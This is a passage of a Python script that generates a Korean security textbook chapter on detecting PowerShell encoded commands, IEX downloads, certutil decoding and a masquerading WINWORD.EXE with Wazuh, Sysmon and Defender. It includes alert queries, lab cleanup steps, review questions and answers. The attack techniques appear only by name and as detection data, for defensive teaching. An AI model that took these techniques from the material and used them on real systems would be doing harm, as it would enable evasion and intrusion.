 p('csc가 오류를 내면 w.cs의 마지막 \'@가 줄 맨 앞에 있는지 확인한다. Defender가 WINWORD.EXE를 격리했다면 1116 · 1117을 사건 노트에 적고 이 절은 화면 5-12와 표로 대신한다. Defender는 끄지 않는다.'))

b.section('5.7  실습 경보 한 번에 보기',
 p('Discover의 시간 범위를 실습한 1분으로 좁히고 Windows 쪽 경보를 한 번에 찾는다. 시간 범위는 오른쪽 위 날짜를 눌러 Absolute로 바꾼다. 책의 실행은 00:08~00:09(KST)였다.'),
 c('agent.name:"office-win01" and rule.id:("92057" or "91809"\n  or "92073" or "92217" or "92066" or "92052")','이 장의 실습이 만든 Windows 경보를 모두 본다.','괄호 안의 or로 규칙 ID 여섯 개를 고른다. 한 줄로 입력한다.','일곱 건이 나온다. 92057이 두 건이다.',where=DISC,prefix='Q'),
 screen('discover-ch5-alerts','5장 실습의 Windows 경보 일곱 건(시간 범위 00:08~00:09).'),
 p('91837은 이 검색에서 뺐다. 책의 실행에서 측정 도구의 iex 블록이 같은 규칙에 걸려 화면에 섞이기 때문이다. 독자는 넣어도 된다. web 서버의 31101은 agent.name이 xoc-manager이므로 Q05-03으로 따로 본다.'),
 table(['실습','경보가 된 기록','경보가 없는 기록'],[
 ['-EncodedCommand','Sysmon 1 → 92057(12) · 4104 1657 → 91809(10)','4104 1661(복원된 명령)'],
 ['IEX 다운로드','4104 1667 → 91837(4) · 웹 접근 로그 → 31101(5)','Sysmon 1 · Sysmon 3'],
 ['-Command { }','Sysmon 1 → 92057(12)','4104 1678(Warning)'],
 ['certutil -decode','Sysmon 1 → 92073(6)','Sysmon 11 p.b64 · p.txt'],
 ['WINWORD.EXE','Sysmon 11 → 92217(6) · Sysmon 1 → 92066(4) · 92052(4)','Sysmon 1 csc.exe']],[26,62,39]),
 p('같은 1분에 실습과 무관한 경보도 있었다. 새 PowerShell이 시작할 때마다 만든 __PSScriptPolicyTest 임시 파일이 92213(수준 15)을 세 번 냈다. 3장 · 4장과 같은 원인이다. Defender의 5007(설정 변경) 여섯 건이 62154(수준 5)가 되었다. 인터넷이 없는 실습망에서 Defender가 클라우드 조회 실패 시각을 갱신한 기록이다. 탐지 기록 1116 · 1117은 없었다.'),
 box('blind','경보 이름에 WINWORD.EXE나 certutil이 있어도 그 자체로는 판단할 수 없다. Image 경로, 서명, 부모 ProcessGuid, 명령 줄을 함께 본다. 수준 15인 92213이 가장 높았지만 실습과 무관했다.'))

b.section('5.8  원상복구',
 p('이 장에서 만든 파일 네 개와 작업 폴더를 지운다. 지우기 전에 대상이 이 장에서 만든 그대로인지 다시 확인한다. 이벤트 로그는 지우지 않는다.'),
 c("Get-ChildItem -LiteralPath $dir | Select-Object FullName,Length | Format-Table -AutoSize\nGet-Process WINWORD -ErrorAction SilentlyContinue | Select-Object Id,Path",'지울 파일과 실행 중인 WINWORD 프로세스를 확인한다.','-ErrorAction SilentlyContinue는 프로세스가 없을 때 오류를 숨긴다.','아래 네 파일만 있고 WINWORD 프로세스는 없다. 다르면 지우지 말고 원인부터 조사한다.',where=WPS),
 code('FullName                               Length\n--------                               ------\nC:\\Windows\\Temp\\book2_ch05\\p.b64           22\nC:\\Windows\\Temp\\book2_ch05\\p.txt           15\nC:\\Windows\\Temp\\book2_ch05\\w.cs           315\nC:\\Windows\\Temp\\book2_ch05\\WINWORD.EXE   4096'),
 c("Remove-Item -LiteralPath \"$dir\\p.b64\"\nRemove-Item -LiteralPath \"$dir\\p.txt\"\nRemove-Item -LiteralPath \"$dir\\w.cs\"\nRemove-Item -LiteralPath \"$dir\\WINWORD.EXE\"\n(Get-ChildItem -LiteralPath $dir | Measure-Object).Count",'파일 네 개를 하나씩 지우고 폴더가 비었는지 센다.','파일 이름을 하나씩 지정한다. 와일드카드(*)를 쓰지 않는다.','0이 나온다.',where=WPS),
 c("Remove-Item -LiteralPath $dir\nTest-Path -LiteralPath $dir\nGet-Service WazuhSvc,Sysmon64 | Format-Table Name,Status\nGet-MpComputerStatus | Format-List RealTimeProtectionEnabled,IsTamperProtected\nGet-ExecutionPolicy -List",'빈 폴더를 지우고 센서, Defender, 실행 정책이 기준값과 같은지 확인한다.','빈 폴더이므로 -Recurse가 필요 없다. 나머지는 C05-01~C05-03과 같다.','False, 두 서비스 Running, Defender 두 값 True, 실행 정책 모두 Undefined이다.',where=WPS),
 table(['점검 항목','확인'],[
 ['C:\\Windows\\Temp\\book2_ch05 없음(Test-Path False)',''],
 ['WINWORD 프로세스 없음',''],
 ['WazuhSvc · Sysmon64 Running',''],
 ['Defender 실시간 보호 · 변조 방지 True',''],
 ['실행 정책 다섯 범위 Undefined(바꾸지 않았음)',''],
 ['사건 노트에 p.txt 해시와 Sysmon · 4104 기록 번호를 적었다','']],[90,37]))

b.section('5장 정리',
 h('핵심 정리'),ul(
 '-EncodedCommand의 명령 줄에는 Base64만 남는다. 4104에는 복원된 명령이 남고, [Text.Encoding]::Unicode.GetString으로 직접 풀 수도 있다. 92057(수준 12)은 인코딩했다는 사실만 알려 준다.',
 '4104의 ProcessId는 블록을 실행한 PowerShell의 프로세스 번호이다. Sysmon 1의 ProcessId와 같으므로 명령 줄과 실제 실행한 코드를 이을 수 있다.',
 'IEX 다운로드는 Windows에 Sysmon 1 · Sysmon 3 · 4104로, web 서버에 접근 로그로 남는다. 양쪽 주소가 다르므로 시각, 포트, 경로로 잇는다.',
 'PowerShell은 의심 문자열이 든 블록을 Warning으로 남긴다. 글자만 보므로 조사 명령도 Warning이 된다. Warning이어도 Wazuh 경보가 아닐 수 있으므로 archives에서 찾는다.',
 'certutil -decode는 정상 프로그램으로 파일을 만드는 방법이다. 입력 · 출력 파일은 Sysmon 11로, 결과는 해시로 남긴다.',
 '이름은 증거가 아니다. 경로, 서명, Company, 부모 · 자식 ProcessGuid로 판단한다.'),
 h('확인 문제'),ol(
 'Sysmon 1의 CommandLine에 -EncodedCommand JABjAD0A…가 있다. 무엇을 실행했는지 두 가지 방법으로 확인하라.',
 '4104 기록의 수준이 Verbose이다. 이 블록은 안전하다고 할 수 있는가?',
 'Sysmon 3의 SourceIp는 172.30.70.2인데 web 서버 로그의 주소는 10.20.70.10이다. 같은 연결인지 무엇으로 확인하는가?',
 '독자는 인코딩하지 않았는데 C05-12의 Sysmon 1 명령 줄에 -encodedCommand가 있다. 이유는 무엇인가?',
 'Discover에서 4104 1678이 검색되지 않는다. 이 기록이 Manager에 도착하지 않았다고 할 수 있는가?',
 '프로세스 이름이 WINWORD.EXE이고 자식이 cmd.exe이다. 무엇을 더 확인해야 진짜 Word인지 판단할 수 있는가?'),
 h('확인 문제 해설'),ol(
 '같은 프로세스(ProcessId)의 4104 ScriptBlockText를 본다. 또는 Base64 문자열을 [Text.Encoding]::Unicode.GetString([Convert]::FromBase64String(\'…\'))로 직접 푼다.',
 '할 수 없다. 수준은 PowerShell이 글자로 판단한 것이다. 이번 실습의 IEX 다운로드(1667)도 Verbose였다. 내용을 읽고 판단한다.',
 '시각(초 단위), 목적지 주소와 포트 10.20.32.80:8080, 요청 경로로 잇는다. Windows 실습 PC는 실습망으로 나갈 때 주소가 바뀐다.',
 'PowerShell 안에서 powershell.exe -Command에 중괄호 블록을 주면 PowerShell이 블록을 Base64로 바꿔 넘기기 때문이다. -inputFormat xml -outputFormat xml이 함께 붙는다.',
 '할 수 없다. 경보가 될 규칙이 없었을 뿐이다. archives에서 eventRecordID와 eventID로 찾으면 있다.',
 'Image 경로(C:\\Program Files 아래인지), 서명과 Company, 부모 프로세스, Sysmon 11에서 그 파일을 만든 프로세스를 확인한다.'),
 h('더 읽을거리'),
 p('PowerShell의 스크립트 블록 로깅과 Warning으로 남는 경우를 설명한다.'),
 link('Microsoft Learn · about_Logging_Windows','https://learn.microsoft.com/powershell/module/microsoft.powershell.core/about/about_logging_windows'),
 p('-EncodedCommand와 -Command의 스크립트 블록 처리를 설명한다.'),
 link('Microsoft Learn · about_PowerShell_exe','https://learn.microsoft.com/powershell/module/microsoft.powershell.core/about/about_powershell_exe'),
 link('Microsoft Learn · certutil','https://learn.microsoft.com/windows-server/administration/windows-commands/certutil'),
 p('이 장의 동작에 해당하는 MITRE ATT&CK 기법이다.'),
 link('MITRE ATT&CK · T1059.001 PowerShell','https://attack.mitre.org/techniques/T1059/001/'),
 link('MITRE ATT&CK · T1140 Deobfuscate/Decode Files or Information','https://attack.mitre.org/techniques/T1140/'),
 link('MITRE ATT&CK · T1036 Masquerading','https://attack.mitre.org/techniques/T1036/'))

b.section('5장 참고 자료',
 h('[1] xOC Range Core 릴리스'),
 p('이 장의 실측에 쓴 Core 릴리스이다. 5장을 위해 Core를 바꾸지 않았다.'),
 link('xOC Range Core 릴리스 · '+RELEASE,'https://github.com/mrgrit/hack_ir_release/releases'),
 h('[2] Sysmon'),
 link('Microsoft Learn · Sysmon','https://learn.microsoft.com/sysinternals/downloads/sysmon'))

if __name__=='__main__':
    b.save()
